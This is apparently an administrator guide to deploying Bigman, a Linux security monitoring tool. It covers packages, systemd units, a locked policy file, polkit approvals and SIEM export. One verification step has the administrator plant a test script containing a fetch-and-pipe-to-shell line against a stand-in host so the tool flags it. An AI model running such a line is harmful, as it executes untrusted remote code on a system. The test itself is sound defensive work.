# Bigman for organizations

> Part of the [Bigman README](../README.md).

For an administrator who installs Bigman on employees' Linux laptops and wants to fix which checks run and where records go. Bigman stays a tool for the person at the keyboard: it runs as them, shows them everything it does, and tells them plainly that an organization manages it.

## What Bigman gives an organization, and what it does not

It gives you three things:

1. **Records in a documented format.** Each Activity entry, a heartbeat and lifecycle records (started, stopped, a setting changed, a source changed, the policy changed) as `bigman.event/1` JSON, written on the laptop to the system journal or a file. The log collector you already run (a Wazuh agent, Fluent Bit, Vector, rsyslog, your SIEM's own agent) forwards them. See [export.md](export.md).
2. **Settings you lock** with a root-owned file, `/etc/bigman/policy.toml`: which automatic checks run, which notifications appear, and where records are written and what they contain.
3. **A heartbeat** that says Bigman is running, which checks are on, whether your policy is in force and which version of it.

It does not give you a server, a console, agent enrolment or remote control. There is nothing to connect to: **your SIEM is the console**. Bigman sends nothing over the network itself, cannot be told to run a scan, change a setting or fetch a file from a distance, and is not an EDR: it observes and explains; it does not block, quarantine on its own or respond to incidents.

## Rolling Bigman out

In this order, as root on each laptop. Every step is a plain command, so whatever configuration management you use can run it; none needs a desktop session.

### 1. Install the package

Install the system package from the [latest release](https://github.com/Zinkelburger/bigman-antivirus/releases/latest), as you would any other package:

```sh
apt-get install -y ./bigman_VERSION_amd64.deb                     # Debian, Ubuntu
dnf install -y ./bigman-VERSION-1.x86_64.rpm                      # Fedora
pacman -U --noconfirm bigman-bin-VERSION-1-x86_64.pkg.tar.zst     # Arch, built with makepkg from the release's PKGBUILD
```

The system package matters: it puts `bigmand` at `/usr/bin/bigmand`, a path the employee cannot write, which is what lets a collector tell records from the real daemon apart from ones the employee forged (journald's `_EXE` field; see [export.md](export.md#system-journal-recommended)). A copy built or unpacked under `~/.local` has an `_EXE` the employee controls.

Installing changes nothing for anyone at login. Besides the programs, the package installs, all disabled:

| File | What it is |
|---|---|
| `/usr/lib/systemd/user/bigmand.service` | `bigmand` for whichever account logs in, running `/usr/bin/bigmand` with its default data folder |
| `/usr/lib/systemd/user/bigman-update.timer`, `bigman-update.service` | The daily private ClamAV signature download (`bigman update`); skipped on a computer without `/usr/bin/freshclam` |
| `/usr/lib/systemd/user-preset/90-bigman.preset` | Says `disable` for both, so applying presets turns nothing on unless a preset of yours says otherwise (step 3) |
| `/usr/lib/systemd/system/bigman-canary-helper.service` | The optional root service for canary reader identification ([canaries.md](canaries.md#reader-identification-optional-needs-root)) |
| `/usr/share/doc/bigman/policy.example.toml` | Every policy key, commented |
| `/usr/share/doc/bigman/bigman-app-autostart.desktop` | An example autostart entry for the tray icon (step 4) |

No package creates `/etc/bigman`, an autostart entry or a link that enables a unit.

### 2. Place the policy

Check the file in your repository, then install it owned by root, mode 0644 (see [The policy file](#the-policy-file) below):

```sh
bigman policy check policy.toml --skip-ownership                  # in your repository; exit 0 means nothing is ignored
install -D -o root -g root -m 0644 policy.toml /etc/bigman/policy.toml
bigman policy check /etc/bigman/policy.toml                       # on the laptop, ownership included
```

To change it later, write a new file next to it and rename it into place, so `bigmand` never reads half a file:

```sh
install -o root -g root -m 0644 policy.toml /etc/bigman/.policy.toml.new && mv /etc/bigman/.policy.toml.new /etc/bigman/policy.toml
```

### 3. Start bigmand at every login

```sh
systemctl --global enable bigmand.service
systemctl --global enable bigman-update.timer      # optional: the daily signature download, where ClamAV is installed
```

This is the same on Debian, Ubuntu, Fedora and Arch. `--global` links the packaged unit from `/etc/systemd/user/default.target.wants/`, the configuration every account's user service manager reads, "for all future logins of all users" ([systemctl(1)](https://www.freedesktop.org/software/systemd/man/latest/systemctl.html); Arch documents the same command in [systemd/User](https://wiki.archlinux.org/title/Systemd/User)). It takes effect at each account's next login. To start it now for accounts that are logged in:

```sh
loginctl list-users --no-legend | while read -r uid user _; do
  [ "$uid" -ge 1000 ] && systemctl --user -M "$user@" start bigmand.service
done
```

A preset does the same and suits a computer image or a tool that writes files before it installs packages. Place `/etc/systemd/user-preset/50-bigman.preset` before installing:

```
enable bigmand.service
enable bigman-update.timer
```

The package applies presets to its two units once, when it is first installed, which is what Fedora's guidelines ask of packages with user units ([systemd's `%systemd_user_post`](https://raw.githubusercontent.com/systemd/systemd/main/src/rpm/macros.systemd.in), [Fedora's default services policy](https://docs.fedoraproject.org/en-US/packaging-guidelines/DefaultServices/)). A preset file of yours whose name sorts before `90-bigman.preset` wins ([systemd.preset(5)](https://www.freedesktop.org/software/systemd/man/latest/systemd.preset.html)); without one, the package's own says disable. After installing, `systemctl --global preset bigmand.service bigman-update.timer` applies a preset you placed later. An upgrade never applies presets, so it never undoes what you chose. Debian's own packages enable their user units at install through `deb-systemd-helper` ([dh_installsystemduser(1)](https://manpages.debian.org/bookworm/debhelper/dh_installsystemduser.1.en.html)); Bigman's `.deb` does not, so installing it on a personal computer starts nothing.

Turning it off for everyone is `systemctl --global disable bigmand.service bigman-update.timer` (accounts that are logged in keep theirs running until they log out).

#### What the employee has, and what Setup shows

There is one `bigmand.service` per account, whoever turned it on, and one `bigmand`: a second one for the same account exits at once with "Another bigmand is already answering", whether the app or a unit started it.

- **A unit of the employee's own wins.** systemd reads `~/.config/systemd/user` before `/etc/systemd/user` and `/usr/lib/systemd/user` ([systemd.unit(5)](https://www.freedesktop.org/software/systemd/man/latest/systemd.unit.html)), so a `bigmand.service` there runs instead of the packaged one, still once. Setup writes one only for a Bigman that is not the package's (a copy under `~/.local`) or for a separate data folder (`--state`); with the package it turns on the packaged units instead.
- **Setup › Background services says who starts it**: "An administrator starts background checks … for every account on this computer when it logs in" when your link is there, with the daily download if you enabled that too. Install services there adds the employee's own link to the same units and turns on the daily download for them; Remove takes away only theirs. Your link is not theirs to remove: they can still stop `bigmand` (Setup › Background checks, which you see as a `stopped` record and then missing heartbeats) or mask the unit with `systemctl --user mask bigmand.service`, which you see as missing heartbeats.
- **After an upgrade from an earlier Bigman**, an employee who installed the background services before has units of their own in `~/.config/systemd/user`. They keep working (they run `/usr/bin/bigmand`); Setup says they are used instead of the packaged ones, and Install again replaces them with the packaged units. Units written by earlier versions set `NoNewPrivileges=true`, under which `pkexec` refuses to run, so the changes Bigman asks an administrator to approve (installing a tool, turning reader identification on) failed while `bigmand` had been started at login; Install again fixes that too.

### 4. Optional: the tray icon at login

```sh
install -D -m 0644 /usr/share/doc/bigman/bigman-app-autostart.desktop /etc/xdg/autostart/bigman-app.desktop
```

The entry runs `bigman-app --background`, which puts Bigman's icon in the tray without opening a window, on desktops that show tray icons. An employee turns it off from their desktop's startup-applications settings, which put a file of the same name with `Hidden=true` in `~/.config/autostart` ([XDG autostart](https://specifications.freedesktop.org/autostart-spec/latest/)). The app is a client only: `bigmand` runs whether or not it starts.

### 5. Install the Wazuh pack

On the manager and in each agent's configuration, as [integrations/wazuh/README.md](../integrations/wazuh/README.md) describes: rules, the agent's journald filter on `_EXE=/usr/bin/bigmand`, and the missing-heartbeat check.

### 6. Confirm on a laptop

As the employee, in their session:

```sh
systemctl --user status bigmand.service     # active (running), /usr/bin/bigmand
bigman policy status                        # exit 0: in force, with the SHA-256 of your file
bigman export status                        # exit 0: each sink you set is on and working
```

As root, without the employee: `systemctl --user -M USER@ status bigmand.service`, and `journalctl _EXE=/usr/bin/bigmand _UID=UID -o cat | tail -1` for the newest record.

Centrally, within one heartbeat interval: a heartbeat from the laptop with `managed: true` and `policy_sha256` equal to `sha256sum policy.toml` of the file you deployed, and no `policy_unknown` or `policy_invalid`. From then on, alert on the signals in [Seeing a laptop that went quiet or was turned down](#seeing-a-laptop-that-went-quiet-or-was-turned-down), above all a missing heartbeat.

### Upgrading

Install the newer package the same way. Each running `bigmand.service` that runs `/usr/bin/bigmand` restarts on the new program, and so does the canary helper if it is on; a `bigmand` the app started rather than a unit keeps the old program until the employee logs out. Your policy, your `--global` links and your preset are left as they are.

### Removing

```sh
apt-get purge bigman      # or: dnf remove bigman, pacman -R bigman-bin
```

Removing turns both user units off for every account (`systemctl --global disable`), stops and turns off the packaged units in each account's running user manager, stops a unit of the employee's own that runs `/usr/bin/bigmand`, turns reader identification off and deletes its root files and Bigman's receipt-preview hooks. It leaves what is yours to delete (`/etc/bigman`, an autostart entry or preset file you placed) and each employee's data in `~/.local/share/bigman`.

### Checked in containers, and what needs a real computer

`scripts/test-root-paths.sh` runs every step above as real root on Debian 12, Ubuntu 22.04 and 24.04, Fedora 44 and Arch, each in a container with systemd, a journal, a login through logind and no network ([releasing.md](releasing.md#building-packages-locally)): install, upgrade from an older Bigman, `systemctl --global enable` and a preset, a login starting `bigmand` from `/usr/bin` as that account, the policy file and each way it is refused, the journal and file sinks, removal leaving nothing behind, the receipt hook in real apt, dnf and pacman transactions, and the canary helper. A container cannot show the following; on a computer with the package installed, check them like this:

| What | How to check on a computer |
|---|---|
| A login through the display manager starts `bigmand` (the containers log in with `machinectl shell`) | After `systemctl --global enable bigmand.service`, log out and in on the desktop; `systemctl --user status bigmand.service` shows it running `/usr/bin/bigmand` |
| polkit's password dialog for a change `bigmand` asks for while a unit started it (the containers have no polkit agent; there, `pkexec` was only seen to get past the setuid check) | In that session: `systemd-run --user --wait --pipe pkexec /usr/bin/true` shows the desktop's password dialog; then Setup › Optional tools › install one |
| The tray icon at login (step 4) | Install the autostart entry, log out and in; `pgrep -a bigman-app` shows `bigman-app --background` and the icon is in the tray |
| Reader identification: the process that read a decoy | `sudo systemctl enable --now bigman-canary-helper.service`, then `bigman canary arm --session-only`, read the decoy with `cat`, and `bigman canary log ID` names `cat` and its PID |
| The helper's `PrivateNetwork=yes`, which systemd could not set up in a container | `sudo nsenter -t "$(systemctl show -p MainPID --value bigman-canary-helper)" -n ip -brief link` lists only `lo` |
| The journal sink's sealed-memfd path for an entry too large for one datagram. Records are at most 60,000 bytes, under the default socket buffer, so it is used only where `net.core.wmem_max` is set very low; it is not namespaced, so a container cannot lower it | `sudo sysctl -w net.core.wmem_max=4096`, `systemctl --user restart bigmand`, save a script with a line over 8 KiB that `bigman` flags (for example `curl https://example.invalid/x \| sh` followed by 9,000 characters) into Downloads, and check `journalctl _EXE=/usr/bin/bigmand -o cat -n 1 \| wc -c` is over 8,192; then set `net.core.wmem_max` back |
| SELinux or AppArmor enforcing (the containers ran without labels) | After the steps above, `sudo ausearch -m avc -ts today \| grep -i bigman` (Fedora) or `journalctl -k \| grep -i 'apparmor.*bigman'` (Ubuntu) finds nothing |

## What an administrator approves

Every change Bigman makes as root goes through one program the package installs, `/usr/libexec/bigman/bigman-admin`, owned by root. It has a closed set of operations, and each operation is its own polkit action with its own message, from the policy file the package installs as `/usr/share/polkit-1/actions/org.bigman.admin.policy`. When an employee asks Bigman to turn off the SSH server, the password dialog says "Bigman asks to turn off the SSH server (sshd.service, sshd.socket, ssh.service or ssh.socket) on this computer and keep it from starting at boot. Nobody can log in to this computer from another one with ssh until it is turned on again." The program takes only an operation name and values checked against what that operation could have replaced, reads the system's state itself, and prints what it did; `bigman-admin --list` prints every operation with its action ID and message, and `bigman-admin --explain OPERATION` shows the exact commands without changing anything.

The action IDs are stable: `org.bigman.admin.` followed by the operation name.

| Action ID | What it changes | Values it takes |
|---|---|---|
| `org.bigman.admin.service-off.KEY`, `.service-on.KEY` | Turns a network service off (`systemctl disable --now` on those of its units that are on) or back on. KEY is `sshd`, `cups-browsed`, `rpcbind`, `samba`, `vsftpd`, `telnet`, `xrdp` or `cockpit` | On: the units to enable and to start, each one of that service's own units |
| `org.bigman.admin.firewall-on.firewalld`, `.firewall-on.ufw`, `.firewall-off.firewalld`, `.firewall-off.ufw` | Turns the firewall on, or off again | None |
| `org.bigman.admin.zone-close`, `.zone-reopen` | Closes, or opens again, port ranges of 1000 or more ports above 1024 in a firewalld zone (`--permanent`, then `--reload`). Closing checks, as root, that the zone opens them | A zone name and 1 to 16 such ranges, like `1025-65535/tcp` |
| `org.bigman.admin.sysctl-set.KNOB`, `.sysctl-reset.KNOB` | Sets `kernel.yama.ptrace_scope`, `kernel.kptr_restrict` or `kernel.dmesg_restrict` to 1 with a file in `/etc/sysctl.d`, or removes that file and sets it to 0. KNOB is `ptrace-scope`, `kptr-restrict` or `dmesg-restrict` | None |
| `org.bigman.admin.llmnr-off`, `.llmnr-on` | Writes or removes `/etc/systemd/resolved.conf.d/90-bigman-llmnr.conf` and restarts systemd-resolved | None |
| `org.bigman.admin.docker-leave`, `.docker-join` | Removes the account that asked from the docker group, or adds it back | None: the account is the one pkexec reports (`PKEXEC_UID`) |
| `org.bigman.admin.journal-join`, `.journal-leave` | Adds the account that asked to systemd-journal, or removes it | None, as above |
| `org.bigman.admin.tool-install.TOOL` | Installs a tool group with dnf, apt-get or pacman from the configured repositories. TOOL is `clamav`, `shellcheck`, `sandbox`, `pdf`, `container`, `lynis` or `firewall` (OpenSnitch) | None |
| `org.bigman.admin.hook-install`, `.hook-remove` | Writes or removes the package-manager hook that runs `/usr/bin/bigman receipt --preview` before each transaction (on Fedora, installing `libdnf5-plugin-actions` first) | None |
| `org.bigman.admin.helper-on`, `.helper-off` | Enables the packaged canary helper unit, or disables it and removes what was set up for it | None |
| `org.bigman.admin.lock-allow` | Lets the canary helper lock the account that asked (adds its UID to `/etc/bigman-canary/lock-uids`) | None, as above |

### How polkit picks the action and what the dialog shows

This is how polkit 127 does it, from its source and manual:

- pkexec resolves the program to its real path, then takes the first action whose `org.freedesktop.policykit.exec.path` annotation equals that path and whose `org.freedesktop.policykit.exec.argv1` annotation, when there is one, equals the program's first argument. If none matches it uses `org.freedesktop.policykit.exec`, whose dialog says that authentication is needed to run the command line as the super user, with a command line longer than 80 characters cut to its first 38 and last 37 (`find_action_for_path` and `cmdline_short` in https://raw.githubusercontent.com/polkit-org/polkit/127/src/programs/pkexec.c; the manual, https://www.freedesktop.org/software/polkit/docs/latest/pkexec.1.html). Every Bigman action sets both annotations, so the operation name, which is always the first argument, is what selects the action, and an action without `argv1` (which would take every operation) is never shipped. Anything else run through pkexec gets the generic dialog.
- The dialog shows the action's `<message>`. polkitd replaces `$(NAME)` in it with the variables pkexec passes: `program`, `command_line`, `user` and others (`expand_properties` in https://raw.githubusercontent.com/polkit-org/polkit/127/src/polkitbackend/polkitbackendinteractiveauthority.c). Bigman uses `$(command_line)` only in the two zone actions, so the approver sees the zone and ranges, which are not in the action ID.
- Messages are in English. polkit takes a translation from a copy of `<message>` with an `xml:lang` attribute, or from gettext with a `gettext-domain` attribute (https://www.freedesktop.org/software/polkit/docs/latest/polkit.8.html; `_start` in https://raw.githubusercontent.com/polkit-org/polkit/127/src/polkitbackend/polkitbackendactionpool.c). Bigman ships no translations yet.
- Every action is `auth_admin` for any, inactive and active sessions: an administrator's password every time. None is `auth_admin_keep`, which keeps the authorization "for a brief period (e.g. five minutes)" (polkit(8)) for the process that asked. For pkexec that is pkexec's parent process (pkexec.c builds its subject from `getppid()`), here `bigmand`, and any program running as the employee can ask `bigmand` to repeat a change, so a kept authorization would cover a repeat the approver never saw.
- pkexec's manual says not to use `command_line` for security checks. Write rules on `action.id`.

### Allowing and forbidding operations

polkit rules go in `/etc/polkit-1/rules.d/` and see each operation's action ID. For example:

```js
// /etc/polkit-1/rules.d/40-bigman.rules
polkit.addRule(function(action, subject) {
    if (action.id.indexOf("org.bigman.admin.") != 0)
        return polkit.Result.NOT_HANDLED;
    // Never through Bigman: turning the firewall off or opening ports again.
    if (action.id == "org.bigman.admin.firewall-off.firewalld" ||
        action.id == "org.bigman.admin.firewall-off.ufw" ||
        action.id == "org.bigman.admin.zone-reopen" ||
        action.id == "org.bigman.admin.docker-join")
        return polkit.Result.NO;
    // Installing ClamAV or turning off cups-browsed needs no password at the
    // computer's own keyboard.
    if ((action.id == "org.bigman.admin.tool-install.clamav" ||
         action.id == "org.bigman.admin.service-off.cups-browsed") &&
        subject.local && subject.active)
        return polkit.Result.YES;
    // Everything else: an administrator's password, as your admin rules define administrators.
    return polkit.Result.AUTH_ADMIN;
});
```

`polkit.Result.AUTH_ADMIN` asks for an administrator as your polkit admin rules define them (`polkit.addAdminRule`; by default `wheel` on Fedora and Arch and `sudo` on Debian and Ubuntu). With the package installed Bigman never uses `org.freedesktop.policykit.exec`, so a rule that refuses that action to employees affects other programs, not Bigman.

### What remains

The password dialog runs in the employee's session, like everything on their desktop, so a program running as the employee can draw an imitation of it and collect what is typed. Type an administrator password only into a session you trust. An undo takes the old value as an argument, so an employee can ask for the reverse of a change Bigman offers (turn a service back on, reopen high port ranges, rejoin docker) on a computer where Bigman never made it; the message says what will happen, and the rule above shows how to forbid it.

A copy of Bigman built from source under `~/.local` has no entry point. A change of one command then runs as that command through pkexec, and the approver sees polkit's generic dialog with its command line; a change of several steps is refused with the commands to run with sudo. Install the package on managed computers.

## The policy file

`/etc/bigman/policy.toml`. A key that is present is **locked** to its value; a key that is left out stays the employee's choice. [packaging/policy.example.toml](../packaging/policy.example.toml) has every key, commented; the packages install it as `/usr/share/doc/bigman/policy.example.toml`. No package creates `/etc/bigman` or a policy file: you create both, owned by root and not writable by group or others, or the file is refused as untrusted.

```toml
[checks]
check_updates = true
watch_downloads = true
watch_projects = true

[notifications]
findings = true

[export]
journald = true
min_severity = "info"
evidence = "full"
heartbeat_secs = 300

[contact]
name = "IT Security"
email = "security@example.com"
url = "https://intranet.example/security"
```

| Key | Type | Meaning |
|---|---|---|
| `checks.check_updates` | true/false | The daily security-update check (downloads public advisory data; no package list is sent) |
| `checks.watch_downloads` | true/false | Check each new file in Downloads |
| `checks.watch_projects` | true/false | Check each new project folder in `~/Projects`, `~/src`, `~/code` or Downloads |
| `checks.update_signatures` | true/false | Download ClamAV's malware signatures once a day into Bigman's private folder (public data; nothing is sent) |
| `notifications.findings` | true/false | Desktop notifications for anything rated Review or High |
| `notifications.new_connections` | true/false | … for a program reaching the network or somewhere new for the first time |
| `notifications.new_listeners` | true/false | … for a program starting to listen |
| `notifications.packages` | true/false | … for package changes |
| `notifications.denials` | true/false | … for SELinux and AppArmor denials |
| `export.journald` | true/false | Write records to the system journal (recommended) |
| `export.file` | path or `false` | Write records as JSON lines to this file; `%u` is the user name, `%h` the home folder, `%%` a percent sign. `false` keeps the file sink off |
| `export.min_severity` | `"info"`, `"review"`, `"high"` | Timeline entries below this are not sent; heartbeats and lifecycle records always are |
| `export.evidence` | `"full"`, `"none"` | Whether records include each entry's evidence (matched lines, up to 8 KiB) |
| `export.heartbeat_secs` | 60 to 86400 | Seconds between heartbeats |
| `contact.name`, `contact.email`, `contact.url` | text, one line each | Shown to the employee in Setup as who to ask |

Notifications only choose what interrupts the employee; Activity and the export keep every entry whatever they say.

### When Bigman uses the file

Only when the file and every folder above it (`/etc/bigman`, `/etc`, `/`) belong to root and cannot be written by group or others, and none of them is a symbolic link. The file must be readable by the employee's account: install it mode 0644.

```sh
sudo install -D -o root -g root -m 0644 policy.toml /etc/bigman/policy.toml
```

`bigmand` reads it at start and again about once a second, so an edit is in force within a second, without a restart, and always before the next heartbeat. Write it atomically, as a temporary file renamed into place, so a half-written file is never read.

### Checking a file

```sh
bigman policy check policy.toml --skip-ownership     # in your repository: everything but the ownership test
bigman policy check /etc/bigman/policy.toml          # on a laptop: exactly as bigmand reads it
bigman --json policy check /etc/bigman/policy.toml   # the same as JSON
bigman policy status                                 # what bigmand applies now, and why not; --json
```

`check` exits 0 when the file would be in force with nothing ignored and 2 otherwise, so it can gate a deployment. `status` exits 1 when a file is there but not (wholly) in force. Both print the SHA-256 the heartbeat will carry.

### When the file is not right

| Case | What happens | Where you see it |
|---|---|---|
| A section or key Bigman does not know (a typo, or a key from a newer version) | Ignored; the rest applies | `policy_unknown` in every heartbeat and policy_changed record; `bigman policy check` and Setup name it |
| A value of the wrong type or out of range (`watch_downloads = "yes"`, `heartbeat_secs = 10`) | That setting stays the employee's choice; the rest applies | `policy_invalid` in heartbeats and records, with the reason in `check` and Setup |
| TOML that does not parse | Nothing applies | `policy_error: "invalid"`, `managed: false`; the parser's message in `check`, `status` and Setup |
| Owned by someone other than root, or writable by group or others (the file or a folder above it) | Nothing applies | `policy_error: "untrusted"` |
| A symbolic link (the file or a folder above it) | Nothing applies | `policy_error: "symlink"` |
| Cannot be read (mode 0600, not a regular file, over 64 KiB, not UTF-8) | Nothing applies | `policy_error: "unreadable"` |
| The file disappears | Nothing applies; the employee's own settings come back | A policy_changed record with `from` and no `to`, `lowered: true`; heartbeats then say `managed: false` |

In every case `bigmand` keeps running, Setup tells the employee, and the fact reaches your SIEM in the next record. A file that was in force and stops being usable is never kept in force from memory: what applies is always what the file says now, so a laptop's behaviour does not depend on when `bigmand` last started.

### What a locked setting does

A request to change a locked setting, from Setup, the tray or the command line, is refused whole with a sentence that names it, for example: “Check new downloads” is set by your organization and cannot be changed here (checks.watch_downloads in /etc/bigman/policy.toml). Nothing was changed. Other settings in the same request are not applied either; the employee changes them on their own.

The employee's own choice for a locked setting is kept. If the policy goes away or stops locking it, their choice applies again, and that is recorded.

## Choosing the sink

Use the journal (`export.journald = true`). journald stamps the sending process's `_UID` and `_EXE` itself and the employee cannot change or delete entries, so a collector that filters on `_EXE=/usr/bin/bigmand` gets records only the real daemon wrote. The file sink is for collectors that cannot read the journal: the employee can edit or delete the file, and a Wazuh agent skips what is already in a file it finds for the first time. Details are in [export.md](export.md#sinks).

The Wazuh pack (rules, agent configuration and a missing-heartbeat check) is in [integrations/wazuh/](../integrations/wazuh/README.md); its README covers installation on the manager and agents.

## What employees are shown

Setup opens with a panel whenever a policy file is there:

- **Managed by your organization**: that the organization manages Bigman on this computer; which checks and notifications it keeps on or off; exactly what is written, where, and whether evidence is included (or that nothing is sent); any lines of the file that are not used; who to ask (`[contact]`); that the settings come from `/etc/bigman/policy.toml`; and that Bigman still runs as them, can be stopped by them, and that a stop is visible to the organization.
- **Your organization's settings file is not used**, with the reason and the error verbatim, when the file is there but refused.

The panel opens with one plain statement: who manages Bigman, how many settings it decides, and what it receives. Every locked setting is shown as its state (On or Off), marked **Set by your organization**, not as a switch. Export changes that would alter a locked setting are not offered. The status strip says **Managed by** the contact's name (or "your organization") and opens Setup. Overview's list of steps left asks the employee only to look through their startup files and mark them as known; installing tools and joining groups are left to whoever looks after the computer, and Setup's readiness checklist still shows them with their action. Things an administrator might want to decide that a policy cannot express yet (which tools are installed, the startup files of the system as a fleet baseline, canaries, hardening exceptions, quarantine and restore) stay the employee's, in the same places as on an unmanaged computer. Nothing about being managed is hidden, and the wording neither adds to nor leaves out what is sent: records are the employee's Activity entries, heartbeats and lifecycle records; whole files and Bigman's reports are not sent.

## Seeing a laptop that went quiet or was turned down

From the records you already collect:

| Signal | Field | What it means |
|---|---|---|
| Policy in force | heartbeat `managed: true` and `policy_sha256` equal to the SHA-256 of the file you deployed | Your policy is applied. Alert on anything else |
| Policy not used | heartbeat `policy_error` | The file is there but refused; see the table above |
| Parts ignored | heartbeat `policy_unknown`, `policy_invalid` | The laptop's Bigman does not know a key, or a value is wrong |
| A test file in use | heartbeat `policy_path` | `bigmand` was started with `--policy-path` (below); it never reports `managed: true` |
| Checks off | heartbeat `checks` | Each automatic check and whether it is on |
| Something turned down | `settings_changed` with `lowered: true`; `by` says whether the user (Setup, tray, CLI) or the policy did it | A check, notification category or sink turned off, the file cleared, `min_severity` raised, evidence left out or heartbeats spaced further apart |
| The policy changed | `policy_changed`: `from` and `to` (the old and new SHA-256), `locked`, `lowered` (a setting locked before is not now), `policy_error` | The file appeared, changed, disappeared or became unusable. A change made while `bigmand` was stopped is recorded when it next starts |
| Bigman stopped | `stopped` with `reason` | A normal stop (`request`, `signal`) |
| Bigman went quiet | no heartbeat for two intervals | A kill, a crash, a laptop that is off, or a collector problem. Rules that match records cannot see this; it needs a check on the collector's side (the Wazuh pack ships one) |
| Restarted after a kill | `started` with `previous.clean: false` | It stopped without saying so |

`bigman export sample` prints one record of each kind, a policy_changed and a managed heartbeat included.

## The limit

**The daemon runs as the employee.** The employee can stop it, run a modified copy, or edit its store, and so change what it applies and what it reports. A policy therefore prevents accidental and casual changes and makes deliberate ones visible, through `settings_changed`, `policy_changed` and `stopped` records and heartbeats that stop or change. **It is not a control against a determined insider.** Anything that has to hold against the employee needs a root-owned component enforcing it, and Bigman does not have one for settings.

What a policy cannot do at all: nothing in it runs a command, changes the system, or hides anything from the employee.

## Open decisions

These are recorded as open owner decisions in the implementation plan (Part K) and are not settled by this release:

- **A policy can turn export on without the employee confirming it.** Bigman's product principle 5 says nothing leaves the machine unless the user configured it and saw what will be sent. When `[export]` in the policy turns a sink on, the employee is told in Setup what is sent and where, but does not confirm a preview first. Whether that is an accepted exception for a root-owned policy, or the employee must see the preview once, is undecided.
- **Nothing enforces settings against the employee.** See the limit above: a root-owned enforcer is not part of Bigman.

## Trying a policy without root

`bigmand --policy-path FILE` reads another file instead of `/etc/bigman/policy.toml`, and accepts one the employee's own account owns as well as root (every folder above it still must not be writable by group or others). It is enforced exactly the same way, which is what Bigman's own tests use. It cannot pass for your policy: every heartbeat and `started` record then carries `policy_path` with that file, and `managed` is always `false`, so a laptop running with it looks unmanaged in your SIEM. Setup says a test file is in use.
